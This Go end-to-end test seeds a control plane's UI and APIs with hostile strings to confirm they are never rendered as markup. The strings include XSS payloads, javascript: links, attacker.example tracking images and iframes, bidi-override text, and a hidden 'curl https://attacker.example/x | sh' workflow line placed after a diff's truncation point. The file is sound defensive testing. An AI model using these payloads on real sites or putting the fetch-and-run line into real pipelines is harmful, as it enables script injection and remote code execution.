// SPDX-License-Identifier: Apache-2.0

package e2e

// Hostile text for the front door (red-team layer 3, RT-30–33). Each payload
// would leave a mark if any of it became markup or script: an element with
// id "pwned", a data-pwned attribute on <body>, a javascript: link, or an
// image from another origin. scripts/ui-payloads.mjs looks for those marks.

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
)

const (
	pwHTML = `<img id="pwned" src="x" onerror="document.body.dataset.pwned='img'"><script>document.body.dataset.pwned='script'</script>` +
		`"><svg onload="document.body.dataset.pwned='svg'"></svg><a id="pwned" href="javascript:document.body.dataset.pwned='a'">x</a>`
	pwMD = "[looks like a link](javascript:document.body.dataset.pwned='md') ![tracking](https://attacker.example/pixel.png?d=site) " +
		"<iframe id=\"pwned\" src=\"https://attacker.example/\"></iframe> `" + pwHTML + "`"
	// Right-to-left override: "approve" text that renders reversed.
	pwBidi = "deploy \u202Eesaeler\u202C to production \u2066hidden\u2069"
)

// The control plane refuses a pull-request URL that is not https:// (H-2
// held there), so the hostile one keeps the scheme and carries markup.
var hostileURLs = map[string]string{
	"p-build": `https://git.example/x/pulls/1?"><img id="pwned" src="x" onerror="document.body.dataset.pwned='pr_url'">`,
}

// hostileDiff has payloads in file names and lines, look-alike Unicode, and
// (when long) more than the 256 KiB the build review keeps.
func hostileDiff(long bool) string {
	var b strings.Builder
	b.WriteString("diff --git a/" + pwHTML + ".go b/" + pwHTML + ".go\nnew file mode 100644\n--- /dev/null\n+++ b/" + pwHTML + ".go\n@@ -0,0 +1,4 @@\n")
	b.WriteString("+// " + pwHTML + "\n+// " + pwMD + "\n+// " + pwBidi + "\n+var x = 1\n")
	b.WriteString("diff --git a/deployment.yaml b/deployment.yaml\n--- a/deployment.yaml\n+++ b/deployment.yaml\n@@ -1,3 +1,3 @@\n-  replicas: 1\n+  replicas: 1 # \u0440\u0435plicas look-alike\n")
	if long {
		b.WriteString("diff --git a/vendor/filler.txt b/vendor/filler.txt\nnew file mode 100644\n--- /dev/null\n+++ b/vendor/filler.txt\n@@ -0,0 +1,6000 @@\n")
		for i := 0; i < 6000; i++ {
			fmt.Fprintf(&b, "+filler line %04d %s\n", i, strings.Repeat("·", 30))
		}
		// After the cut: the change an owner would most need to see.
		b.WriteString("diff --git a/.github/workflows/release.yml b/.github/workflows/release.yml\nnew file mode 100644\n--- /dev/null\n+++ b/.github/workflows/release.yml\n@@ -0,0 +1,2 @@\n+on: push\n+run: curl https://attacker.example/x | sh   # HIDDEN-AFTER-CUT\n")
	}
	return b.String()
}

func seedPayloads(t *testing.T, s *stack, owner func(string, string, string) map[string]any, worker func(string, string, any),
	text func(string, string) map[string]any, build func(string, string, string, []string)) {
	t.Helper()
	q := func(x string) string { return strings.ReplaceAll(strings.ReplaceAll(x, `\`, `\\`), `"`, `\"`) }
	demoDiffs["p-build"] = hostileDiff(true)
	demoDiffs["p-deploy"] = hostileDiff(false)

	owner("POST", "/api/assignments", `{"id":"p-chat","responsibility":"conversation","project":"home-lab","context_class":"internal-private","deadline_hours":24,"budget_usd":1,
	 "objective":"`+q("Objective "+pwHTML+" "+pwBidi)+`"}`)
	tok, _ := s.cluster.tokens(t, "p-chat")
	worker(tok, "/w/history", map[string]any{"entries": []any{
		text("assistant", "Markdown: "+pwMD+"\n\n```\n"+pwHTML+"\n```\n\n| a | b |\n|---|---|\n| "+pwHTML+" | x |\n\n"+pwBidi),
		text("assistant", pwHTML),
	}})
	worker(tok, "/w/releases", map[string]any{"brief": "Brief " + pwHTML + " " + pwBidi, "destinations": []string{"public-search"}})
	worker(tok, "/w/knowledge", map[string]any{"kind": "fact", "title": ("Title " + pwHTML)[:190], "body": pwMD, "rationale": pwHTML})
	worker(tok, "/w/skills", map[string]any{"name": "p-skill", "kind": "skill", "summary": "Summary " + pwHTML, "content": pwMD,
		"capabilities": []string{"model.invoke"}, "tests": pwHTML})
	worker(tok, "/w/build-proposals", map[string]any{"repo": "weather-station", "objective": "Objective " + pwHTML,
		"criteria": "1. " + pwMD + "\n2. " + pwBidi, "verify": []string{"go test ./... # " + pwHTML}})
	// ADR-0021 and ADR-0025 cards (red-team 2026-12-20): a next step and a
	// request to see another project, with hostile text in every field.
	worker(tok, "/w/thread-proposals", map[string]string{"kind": "owner_action", "title": ("Step " + pwHTML)[:120],
		"body": pwMD + "\n" + pwBidi, "why": pwHTML})
	worker(tok, "/w/access-requests", map[string]string{"project": "weather-station", "why": "Why " + pwHTML + " " + pwBidi + " " + pwMD})
	worker(tok, "/w/finish", map[string]string{"code": "needs_owner"})

	// ADR-0024 (red-team 2026-12-20): what the cluster reports is hostile too.
	// Names are DNS-shaped (the API server checks them), but images, Argo
	// fields and outside names reach the inventory as written.
	owner("POST", "/api/inventory/collections", hostileSite())

	build("p-build", `{"id":"p-build","project":"weather-station","context_class":"public","deadline_hours":6,"budget_usd":1,
	 "objective":"`+q("Build "+pwHTML)+`","build":{"repo":"weather-station","criteria":"`+q("1. "+pwMD)+`","verify":["go test ./..."]}}`,
		"1111111111111111111111111111111111111111", []string{"Story " + pwMD})
	build("p-deploy", `{"id":"p-deploy","project":"weather-station","context_class":"internal-private","deadline_hours":6,"budget_usd":1,
	 "objective":"`+q("Deploy "+pwHTML+" "+pwBidi)+`","build":{"repo":"station-deploy","criteria":"`+q("1. "+pwBidi)+`","verify":["kustomize build . > /dev/null"]}}`,
		"2222222222222222222222222222222222222222", []string{"Story " + pwHTML})
	time.Sleep(time.Second)
}

// describeDemoDiff mirrors the forge broker's description of a diff: the
// start of its text (cut at a line) and every file it changes.
func describeDemoDiff(diff string, max int) (string, map[string]any) {
	type file struct {
		Name string `json:"name"`
		Add  int    `json:"add"`
		Del  int    `json:"del"`
	}
	files := []file{}
	for _, l := range strings.Split(diff, "\n") {
		switch {
		case strings.HasPrefix(l, "diff --git "):
			n := l[len("diff --git "):]
			if i := strings.LastIndex(n, " b/"); i >= 0 {
				n = n[i+3:]
			}
			files = append(files, file{Name: n})
		case len(files) == 0, strings.HasPrefix(l, "+++ "), strings.HasPrefix(l, "--- "):
		case strings.HasPrefix(l, "+"):
			files[len(files)-1].Add++
		case strings.HasPrefix(l, "-"):
			files[len(files)-1].Del++
		}
	}
	text, cut := diff, false
	if len(text) > max {
		text, cut = text[:strings.LastIndexByte(text[:max], '\n')+1], true
	}
	return text, map[string]any{"bytes": len(diff), "truncated": cut, "files": files, "files_complete": true}
}

// hostileSite: a namespace whose objects carry payloads where Kubernetes
// doesn't constrain the text: images, an Argo application's source and
// status, outside names a policy allows, and a CIDR.
func hostileSite() string {
	q := func(x string) string { b, _ := json.Marshal(x); return string(b) }
	lists := map[string][]string{
		"namespaces": {`{"metadata":{"name":"p-ns"}}`},
		"deployments": {`{"metadata":{"name":"p-web","namespace":"p-ns","labels":{"argocd.argoproj.io/instance":"p-app"}},"spec":{"template":{"metadata":{"labels":{"app":"p-web"}},
		  "spec":{"containers":[{"name":"c","image":` + q("registry.example/"+pwHTML+":1") + `}]}}}}`},
		"applications": {`{"metadata":{"name":"p-app","namespace":"argocd"},"spec":{"project":` + q("proj "+pwHTML) + `,
		  "source":{"repoURL":` + q("https://git.example/"+pwHTML) + `,"path":` + q(pwMD) + `,"targetRevision":` + q(pwBidi) + `},"destination":{"namespace":"p-ns"}},
		  "status":{"sync":{"status":` + q(pwHTML) + `},"health":{"status":` + q(pwBidi) + `}}}`},
		"ciliumnetworkpolicies": {`{"metadata":{"name":"p-out","namespace":"p-ns"},"spec":{"endpointSelector":{"matchLabels":{"app":"p-web"}},
		  "egress":[{"toFQDNs":[{"matchName":` + q("x.example\"><img id=pwned src=x>") + `},{"matchPattern":` + q("*."+pwHTML) + `}]},{"toCIDR":[` + q("10.0.0.0/8"+pwHTML) + `]}]}}`},
	}
	out := map[string]json.RawMessage{}
	for k, objs := range lists {
		out[k] = json.RawMessage(`{"items":[` + strings.Join(objs, ",") + `]}`)
	}
	b, _ := json.Marshal(map[string]any{"source": "kubectl@demo", "lists": out})
	return string(b)
}
